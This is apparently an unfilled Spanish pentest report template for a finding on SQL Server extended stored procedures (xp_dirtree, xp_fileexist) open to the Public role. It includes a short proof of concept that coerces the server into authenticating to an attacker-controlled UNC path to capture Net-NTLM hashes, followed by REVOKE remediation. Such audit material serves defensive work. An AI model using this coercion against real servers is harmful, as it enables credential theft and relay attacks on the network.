---
category: "CNF"
cvss: "5.3"
---
### Procedimientos Almacenados de SQL Server Habilitados
La revisión de los servidores SQL listados anteriormente reveló que procedimientos almacenados extendidos nativos como "xp_fileexist" y "xp_dirtree" estaban habilitados y eran accesibles por usuarios con bajos privilegios que son miembros del rol "Public".

Un atacante podría aprovechar estos procedimientos almacenados para forzar a la instancia de SQL Server a autenticarse ante un host remoto controlado por el atacante. La conexión desencadenada incluirá automáticamente un desafío de autenticación que contiene las credenciales de Windows cifradas (hash) de la cuenta que ejecuta la instancia de SQL Server.

La siguiente prueba de concepto muestra cómo se pueden obtener los hashes Net-NTLM de la cuenta de servicio bajo la que se ejecuta el servidor SQL, utilizando el script público de Python "mssqlclient.py" del conjunto de herramientas Impacket:


{==POC==}
`$ mssqclient.py domain/user:password@target`
```
{==PASTE_OUTPUT==}
xp_dirtree \\\\ip\\share

{==PASTE_OUTPUT_RESPONDER==}
```
El comando anterior es equivalente a ejecutar la siguiente consulta directamente en el servidor:

```
exec master.sys.xp_dirtree '\\ip\',1, 1
```
#### Impacto: Medio
Los procedimientos almacenados habilitados pueden ser utilizados por usuarios sin privilegios que hayan obtenido acceso previo al servidor. Un atacante autenticado puede forzar una conexión hacia un sistema de su elección, lo que podría permitirle intentar descifrar el hash NTLM de forma offline, o retransmitir la conexión hacia otro sistema. Esto podría resultar en el compromiso de otros sistemas de la red.
#### Probabilidad: Medio
Un atacante necesitaría primero obtener acceso a los servidores SQL. Adicionalmente, el servidor SQL debe ejecutarse bajo una cuenta con privilegios sobre otros sistemas o bases de datos, o la cuenta debe tener una contraseña débil. OPTION Nótese que esto {==not==} fue observado en los sistemas mencionados anteriormente.
#### Recomendación
Se recomienda revocar los privilegios de ejecución (EXECUTE) sobre los procedimientos "xp_fileexist" y "xp_dirtree" para inicios de sesión y roles no administrativos. A continuación se muestra un ejemplo de los comandos para el rol "Public":
```
REVOKE EXECUTE ON xp_fileexist to Public
REVOKE EXECUTE ON xp_dirtree to Public
```
Consulte la siguiente URL para más información:

https://docs.microsoft.com/en-us/sql/relational-databases/stored-procedures/delete-a-stored-procedure?view=sql-server-ver15
